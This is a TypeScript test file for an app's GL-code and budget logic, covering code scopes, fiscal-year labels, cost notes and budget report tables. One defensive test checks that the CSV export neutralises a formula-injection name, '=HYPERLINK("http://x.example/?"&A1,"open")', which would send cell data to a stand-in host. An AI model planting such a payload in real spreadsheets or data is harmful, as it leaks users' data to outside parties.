// GL codes and budgets in the app, the pure part (contracts §122.9–122.12): which codes a form
// offers, how a fiscal year reads, the soft notes of Add cost and of a purchase order, and the three
// tables of Reports → Budget (the screen in the site's currency with «Over by …», the CSV in plain
// numbers; a total per currency, never across currencies).

import { type Actor, type BudgetRow, budgetStatus, type SpendLine } from "@lkup/schema";
import { reportCsvText } from "@lkup/schema/report-data";
import { describe, expect, it } from "vitest";
import {
  budgetByGlTable,
  budgetByMonthTable,
  budgetBySiteTable,
  budgetFileName,
  costNote,
  fiscalYearLabel,
  type GlCodeRow,
  glCodeLabel,
  glCodeScopes,
  glCodesInReach,
  hasActiveCodeInReach,
  mayMapGlCodes,
  poNeed,
  unbudgetedSpend,
} from "./budgets.ts";
import { autoMapPartColumns } from "./part-import.ts";
import { parseReason } from "./payload-form.ts";
import { autoMapWoColumns } from "./wo-import.ts";

const A = "siteA";
const B = "siteB";
const code = (id: string, c: string, site: string | null, active = true): GlCodeRow => ({
  id,
  site_id: site,
  code: c,
  name: `Name ${c}`,
  active,
  deleted: false,
});
const CODES = [
  code("g1", "6100", null),
  code("g2", "6200", A),
  code("g3", "6300", B),
  code("g4", "6400", null, false),
  { ...code("g5", "6500", null), deleted: true },
];

describe("who writes GL codes and maps categories (contracts §122.7, review M4)", () => {
  const person = (role: Actor["role"], siteRoles: Record<string, Actor["role"]> | null): Actor => ({
    person_id: "p",
    role,
    site_ids: siteRoles ? Object.keys(siteRoles) : [],
    ...(siteRoles ? { site_roles: siteRoles } : {}),
  });

  it("an administrator adds a code for all sites and for their sites; a manager only for the sites they manage", () => {
    expect(glCodeScopes(person("admin", { [A]: "admin", [B]: "admin" }))).toEqual([null, A, B]);
    expect(glCodeScopes(person("manager", { [A]: "manager", [B]: "operator" }))).toEqual([A]);
    expect(glCodeScopes(person("manager", { [A]: "technician", [B]: "manager" }))).toEqual([B]);
    expect(glCodeScopes(person("technician", { [A]: "technician" }))).toEqual([]);
    expect(glCodeScopes(person("admin", null))).toEqual([]);
    expect(glCodeScopes(null)).toEqual([]);
  });

  it("only an administrator maps categories to accounts and changes an org-wide code; nobody without a site", () => {
    expect(mayMapGlCodes(person("admin", { [A]: "admin" }))).toBe(true);
    expect(mayMapGlCodes(person("manager", { [A]: "manager", [B]: "manager" }))).toBe(false);
    expect(mayMapGlCodes(person("technician", { [A]: "technician" }))).toBe(false);
    expect(mayMapGlCodes(person("admin", null))).toBe(false);
    expect(mayMapGlCodes(null)).toBe(false);
  });
});

describe("the codes a form offers (contracts §122.10)", () => {
  it("org-wide and the record's site, active ones; the current one even when inactive; never a deleted one", () => {
    expect(glCodesInReach(CODES, A).map((c) => c.id)).toEqual(["g1", "g2"]);
    expect(glCodesInReach(CODES, B).map((c) => c.id)).toEqual(["g1", "g3"]);
    // a category is the organization's: org-wide codes only
    expect(glCodesInReach(CODES, null).map((c) => c.id)).toEqual(["g1"]);
    // the inactive code a record already names stays on the list
    expect(glCodesInReach(CODES, A, "g4").map((c) => c.id)).toEqual(["g1", "g2", "g4"]);
    expect(glCodesInReach(CODES, A, "g5").map((c) => c.id)).toEqual(["g1", "g2"]);
  });

  it("a select shows only while an active code is in reach", () => {
    expect(hasActiveCodeInReach(CODES, A)).toBe(true);
    expect(hasActiveCodeInReach([code("g4", "6400", null, false)], A)).toBe(false);
    expect(hasActiveCodeInReach([code("g3", "6300", B)], A)).toBe(false);
    expect(hasActiveCodeInReach([], null)).toBe(false);
    expect(hasActiveCodeInReach([code("g2", "6200", A)], null)).toBe(false);
  });

  it("a code reads as «6100 · Name»", () => {
    expect(glCodeLabel(CODES[0])).toBe("6100 · Name 6100");
    expect(glCodeLabel({ code: "6100", name: "" })).toBe("6100");
    expect(glCodeLabel(undefined)).toBe("");
  });
});

describe("a fiscal year in words (contracts §122.3)", () => {
  it("a January start is the year; another start is the range with its months", () => {
    expect(fiscalYearLabel(2026, 1, "en")).toBe("2026");
    expect(fiscalYearLabel(2026, 4, "en")).toBe("Apr 2026 – Mar 2027");
    expect(fiscalYearLabel(2026, 12, "en")).toBe("Dec 2026 – Nov 2027");
    expect(fiscalYearLabel(2026, 10, "es")).toMatch(/^oct\.? 2026 – sept?\.? 2027$/);
  });
});

// ----- a status to read the notes and the tables from -----

const at = (m: number, d = 10) => Date.UTC(2026, m - 1, d, 12);
const NOW = at(6, 15);
const budgets = (rows: Array<[string | null, number]>, site = A): BudgetRow[] =>
  rows.map(([gl, amount], i) => ({
    id: `b${i}`,
    site_id: site,
    year: 2026,
    gl_code_id: gl,
    amount,
  }));
const spend = (
  kind: SpendLine["kind"],
  amount: number | null,
  gl: string | null,
  m = 3,
): SpendLine => ({
  source:
    kind === "labour" ? "labor_entry" : kind === "other" ? "additional_cost" : "inventory_movement",
  id: `${kind}-${m}-${amount}-${gl}`,
  site_id: A,
  kind,
  at: at(m),
  amount,
  gl_code_id: gl,
  work_order_id: null,
  po_line_id: null,
  part_id: null,
  quantity: null,
});
const statusOf = (rows: BudgetRow[], lines: SpendLine[], site = A) =>
  budgetStatus({
    siteId: site,
    year: 2026,
    timeZone: "UTC",
    startMonth: 1,
    now: NOW,
    budgets: rows,
    spend: lines.map((l) => ({ ...l, site_id: site })),
    committed: [],
    codeOf: (id) => id,
  });
const usd = (v: number) => `$${v.toFixed(2)}`;
const words = {
  g1: { code: "6100", name: "Maintenance" },
  g2: { code: "6200", name: "Spare parts" },
};
const codeText = (id: string) => words[id as keyof typeof words] ?? { code: id, name: "" };
const H = {
  code: "GL code",
  name: "Name",
  budget: "Budget",
  spent: "Spent",
  committed: "Committed",
  remaining: "Remaining",
  siteTotal: "Site total",
  noGl: "No GL code",
  over: (a: string) => `Over by ${a}`,
  sum: "sum of GL budgets",
  none: "—",
};

describe("the note of Add cost (contracts §122.12)", () => {
  const status = statusOf(
    budgets([
      [null, 1000],
      ["g2", 100],
    ]),
    [spend("parts", 30, "g2")],
  );

  it("against the code's own row when it has one, else the site's total; none without an amount or a budget", () => {
    expect(costNote(status, "g2", 50)).toEqual({ gl_code_id: "g2", remaining: 70, over: false });
    expect(costNote(status, "g1", 50)).toEqual({ gl_code_id: null, remaining: 970, over: false });
    expect(costNote(status, null, 50)).toEqual({ gl_code_id: null, remaining: 970, over: false });
    expect(costNote(status, "g2", 0)).toBeNull();
    expect(costNote(status, "g2", Number.NaN)).toBeNull();
    expect(costNote(statusOf([], []), "g2", 50)).toBeNull();
  });

  it("over when the code's row or the site's total cannot hold the amount; the row can be short while the total is not", () => {
    expect(costNote(status, "g2", 70.01)?.over).toBe(true);
    expect(costNote(status, "g2", 70)?.over).toBe(false);
    expect(costNote(status, "g1", 970.01)?.over).toBe(true);
  });
});

describe("what an order would use (contracts §122.12)", () => {
  it("the priced lines by the code each is booked to: its own override, else its part's", () => {
    const need = poNeed(
      [
        { part_id: "p1", gl_code_id: null, cost: 50 },
        { part_id: "p1", gl_code_id: null, cost: 25.5 },
        { part_id: "p2", gl_code_id: "g1", cost: 10 },
        { part_id: "p3", gl_code_id: null, cost: null },
        { part_id: "p4", gl_code_id: null, cost: 4 },
      ],
      (part) => (part === "p1" ? "g2" : null),
    );
    expect([...need]).toEqual([
      ["g2", 75.5],
      ["g1", 10],
      [null, 4],
    ]);
  });
});

describe("the tables of Reports → Budget (contracts §122.11)", () => {
  const status = statusOf(
    budgets([
      [null, 100],
      ["g1", 60],
      ["g2", 40],
    ]),
    [spend("labour", 80, "g1"), spend("parts", 30, "g2", 4), spend("other", 5, null, 5)],
  );

  it("Budget by GL code: the screen in money with «Over by», the file in plain numbers", () => {
    const table = budgetByGlTable(status, H, usd, codeText);
    expect(table.columns).toEqual(["GL code", "Name", "Budget", "Spent", "Committed", "Remaining"]);
    expect(table.rows).toEqual([
      ["6100", "Maintenance", "$60.00", "$80.00", "$0.00", "Over by $20.00"],
      ["6200", "Spare parts", "$40.00", "$30.00", "$0.00", "$10.00"],
      ["No GL code", "", "", "$5.00", "$0.00", ""],
      ["Site total", "", "$100.00", "$115.00", "$0.00", "Over by $15.00"],
    ]);
    expect(table.csv?.rows).toEqual([
      ["6100", "Maintenance", "60.00", "80.00", "0.00", "-20.00"],
      ["6200", "Spare parts", "40.00", "30.00", "0.00", "10.00"],
      ["No GL code", "", "", "5.00", "0.00", ""],
      ["Site total", "", "100.00", "115.00", "0.00", "-15.00"],
    ]);
  });

  it("a total made of the code rows says so; a year that is not the current one shows no committed", () => {
    const sum = statusOf(
      budgets([
        ["g1", 60],
        ["g2", 40],
      ]),
      [],
    );
    expect(budgetByGlTable(sum, H, usd, codeText).rows.at(-1)).toEqual([
      "Site total",
      "sum of GL budgets",
      "$100.00",
      "$0.00",
      "$0.00",
      "$100.00",
    ]);
    const past = budgetStatus({
      siteId: A,
      year: 2025,
      timeZone: "UTC",
      startMonth: 1,
      now: NOW,
      budgets: [{ id: "b", site_id: A, year: 2025, gl_code_id: null, amount: 10 }],
      spend: [],
      committed: [],
      codeOf: (id) => id,
    });
    const table = budgetByGlTable(past, H, usd, codeText);
    expect(table.rows.at(-1)?.[4]).toBe("—");
    expect(table.csv?.rows.at(-1)?.[4]).toBe("");
  });

  it("Budget by month: twelve months and a year total; the file in plain numbers", () => {
    const table = budgetByMonthTable(
      status,
      {
        month: "Month",
        labour: "Labour",
        other: "Other costs",
        parts: "Parts received",
        total: "Total",
        cumulative: "Cumulative",
        yearTotal: "Total",
      },
      usd,
    );
    expect(table.rows).toHaveLength(13);
    expect(table.rows[2]).toEqual(["2026-03", "$80.00", "$0.00", "$0.00", "$80.00", "$80.00"]);
    expect(table.rows[3]).toEqual(["2026-04", "$0.00", "$0.00", "$30.00", "$30.00", "$110.00"]);
    expect(table.rows.at(-1)).toEqual(["Total", "$80.00", "$5.00", "$30.00", "$115.00", ""]);
    expect(table.csv?.rows.at(-1)).toEqual(["Total", "80.00", "5.00", "30.00", "115.00", ""]);
  });

  it("Budget by site: a line per site in its own currency, a total per currency — never across them", () => {
    const usdSite = statusOf(budgets([[null, 100]]), [spend("other", 40, null)]);
    const usdTwo = statusOf(budgets([[null, 50]], B), [spend("other", 10, null)], B);
    const eurSite = statusOf(budgets([[null, 200]], "siteC"), [spend("other", 300, null)], "siteC");
    const table = budgetBySiteTable(
      [
        { site: "Main", currency: "USD", status: usdSite },
        { site: "Second", currency: "USD", status: usdTwo },
        { site: "Berlin", currency: "EUR", status: eurSite },
      ],
      {
        site: "Site",
        currency: "Currency",
        budget: "Budget",
        spent: "Spent",
        committed: "Committed",
        remaining: "Remaining",
        total: (c) => `Total (${c})`,
        none: "—",
        over: (a) => `Over by ${a}`,
      },
      (currency) => (v) => `${currency} ${v.toFixed(2)}`,
    );
    expect(table.rows.map((r) => [r[0], r[1], r[2], r[3], r[5]])).toEqual([
      ["Main", "USD", "USD 100.00", "USD 40.00", "USD 60.00"],
      ["Second", "USD", "USD 50.00", "USD 10.00", "USD 40.00"],
      ["Berlin", "EUR", "EUR 200.00", "EUR 300.00", "Over by EUR 100.00"],
      ["Total (EUR)", "EUR", "EUR 200.00", "EUR 300.00", "Over by EUR 100.00"],
      ["Total (USD)", "USD", "USD 150.00", "USD 50.00", "USD 100.00"],
    ]);
    expect(table.csv?.rows.at(-1)).toEqual([
      "Total (USD)",
      "USD",
      "150.00",
      "50.00",
      "0.00",
      "100.00",
    ]);
  });
});

// Review L3 of §122: Spent counted the sites without a budget while Budget and Remaining did not, so the
// total row of a currency did not add up (Budget 1000, Spent 5100, Remaining +900). The total row is the
// sites that HAVE a budget — Remaining is its Budget − Spent − Committed — and a note names the spend of
// the others.
describe("Budget by site: the total row of a currency adds up (review L3)", () => {
  const headers = {
    site: "Site",
    currency: "Currency",
    budget: "Budget",
    spent: "Spent",
    committed: "Committed",
    remaining: "Remaining",
    total: (c: string) => `Total (${c})`,
    none: "—",
    over: (a: string) => `Over by ${a}`,
  };
  const money = () => (v: number) => v.toFixed(2);
  const status = (budget: number | null, spent: number, committed = 0) =>
    ({
      total: {
        gl_code_id: null,
        budget,
        spent,
        committed,
        remaining: budget === null ? null : budget - spent - committed,
        source: budget === null ? null : "site",
      },
    }) as never;

  it("a site without a budget adds to neither Spent nor Remaining of the total: 1000, 100, 900", () => {
    const lines = [
      { site: "A", currency: "USD", status: status(1000, 100) },
      { site: "B", currency: "USD", status: status(null, 5000) },
    ];
    const t = budgetBySiteTable(lines, headers, money);
    expect(t.csv?.rows[2]).toEqual(["Total (USD)", "USD", "1000.00", "100.00", "0.00", "900.00"]);
    expect(t.rows[2]).toEqual(["Total (USD)", "USD", "1000.00", "100.00", "0.00", "900.00"]);
    // the lines above it are as they were: B shows its spend and no budget
    expect(t.rows[1]).toEqual(["B", "USD", "", "5000.00", "0.00", ""]);
    expect(unbudgetedSpend(lines)).toEqual([{ site: "B", currency: "USD", spent: 5000 }]);
  });

  it("the row always adds up: Budget − Spent − Committed = Remaining, over or under, per currency", () => {
    const lines = [
      { site: "A", currency: "USD", status: status(1000, 1200, 50) },
      { site: "B", currency: "USD", status: status(500, 20, 5) },
      { site: "C", currency: "USD", status: status(null, 77) },
      { site: "D", currency: "EUR", status: status(null, 8) },
      { site: "E", currency: "EUR", status: status(300, 100) },
    ];
    const t = budgetBySiteTable(lines, headers, money);
    for (const total of t.csv?.rows.filter((r) => r[0]?.startsWith("Total (")) ?? []) {
      const [, , budget, spent, committed, remaining] = total.map(Number) as number[];
      expect(Math.round(((budget ?? 0) - (spent ?? 0) - (committed ?? 0)) * 100) / 100).toBe(
        remaining,
      );
    }
    expect(t.csv?.rows.find((r) => r[0] === "Total (USD)")).toEqual([
      "Total (USD)",
      "USD",
      "1500.00",
      "1220.00",
      "55.00",
      "225.00",
    ]);
    expect(unbudgetedSpend(lines)).toEqual([
      { site: "C", currency: "USD", spent: 77 },
      { site: "D", currency: "EUR", spent: 8 },
    ]);
  });

  it("no site with a budget in a currency: its total row has no Budget and no Remaining; no spend elsewhere, no note", () => {
    const lines = [{ site: "D", currency: "EUR", status: status(null, 8) }];
    const t = budgetBySiteTable(lines, headers, money);
    expect(t.csv?.rows.at(-1)).toEqual(["Total (EUR)", "EUR", "", "0.00", "", ""]);
    expect(
      unbudgetedSpend([
        { site: "A", currency: "USD", status: status(1000, 100) },
        { site: "Z", currency: "USD", status: status(null, 0) },
      ]),
    ).toEqual([]);
  });
});

describe("the budget CSV guards a GL name a spreadsheet would run as a formula (review L4)", () => {
  it("a code named =HYPERLINK(…) is written with a leading apostrophe; the figures stay figures", () => {
    const status = statusOf(budgets([[null, 100]]), [spend("other", 40, "g1")]);
    const table = budgetByGlTable(
      status,
      {
        code: "GL code",
        name: "Name",
        budget: "Budget",
        spent: "Spent",
        committed: "Committed",
        remaining: "Remaining",
        siteTotal: "Site total",
        noGl: "No GL code",
        over: (a) => `Over by ${a}`,
        sum: "sum",
        none: "—",
      },
      (v) => String(v),
      () => ({ code: "6100", name: '=HYPERLINK("http://x.example/?"&A1,"open")' }),
    );
    const text = reportCsvText(table);
    expect(text).toContain(`6100,"'=HYPERLINK(""http://x.example/?""&A1,""open"")"`);
    expect(text).not.toContain(',"=HYPERLINK');
    // a negative remaining is a number: no apostrophe
    const over = reportCsvText(
      budgetByGlTable(
        statusOf(budgets([[null, 10]]), [spend("other", 40, "g1")]),
        {
          code: "GL code",
          name: "Name",
          budget: "Budget",
          spent: "Spent",
          committed: "Committed",
          remaining: "Remaining",
          siteTotal: "Site total",
          noGl: "No GL code",
          over: (a) => `Over by ${a}`,
          sum: "sum",
          none: "—",
        },
        (v) => v.toFixed(2),
        () => ({ code: "6100", name: "Repairs" }),
      ),
    );
    expect(over).toContain("-30.00");
    expect(over).not.toContain("'-30.00");
  });
});

describe("the file names of the budget CSVs (contracts §122.11)", () => {
  it("by GL code and by month carry the site and the year; by site only the year", () => {
    expect(budgetFileName("by-gl", "Main site", 2026)).toBe("lkup-budget-by-gl-main-site-2026.csv");
    expect(budgetFileName("by-month", "Plant Ü", 2025)).toBe(
      "lkup-budget-by-month-plant-u-2025.csv",
    );
    expect(budgetFileName("by-site", null, 2026)).toBe("lkup-budget-by-site-2026.csv");
    expect(budgetFileName("by-gl", "", 2026)).toBe("lkup-budget-by-gl-2026.csv");
  });
});

describe("the exported gl_code column is ignored by the imports (contracts §122.13)", () => {
  it("the parts import maps every column of parts.csv as before and leaves gl_code unmapped", () => {
    const header = [
      "code",
      "name",
      "manufacturer",
      "part_no",
      "unit",
      "unit_cost",
      "min_qty",
      "max_qty",
      "bin",
      "stock",
      "category",
      "compatible_assets",
      "site",
      "id",
      "available",
      "gl_code",
    ];
    const without = autoMapPartColumns(header.slice(0, -1));
    const mapping = autoMapPartColumns(header);
    expect(mapping.slice(0, -1)).toEqual(without);
    expect(mapping.at(-1)).toBeNull();
  });

  it("the work order import leaves gl_code unmapped, the custom columns and id where they were", () => {
    const header = [
      "number",
      "title",
      "type",
      "status",
      "priority",
      "category",
      "total_cost",
      "id",
      "gl_code",
    ];
    const mapping = autoMapWoColumns(header);
    expect(mapping.at(-1)).toBeNull();
    expect(mapping.slice(0, -1)).toEqual(autoMapWoColumns(header.slice(0, -1)));
  });
});

describe("the refusals of GL codes and budgets are parsed (contracts §122.8)", () => {
  it("each code the authority sends is a kind of its own; anything else stays as it was", () => {
    for (const code of [
      "gl_code_taken",
      "gl_code_scope_fixed",
      "gl_code_out_of_scope",
      "budget_duplicate",
      "budget_key_fixed",
    ]) {
      expect(parseReason(code)).toEqual({ kind: "gl_budget", code });
    }
    expect(parseReason("gl_code_unknown").kind).toBe("other");
    expect(parseReason("fk_missing: gl_code_id")).toEqual({
      kind: "fk_missing",
      field: "gl_code_id",
    });
  });
});
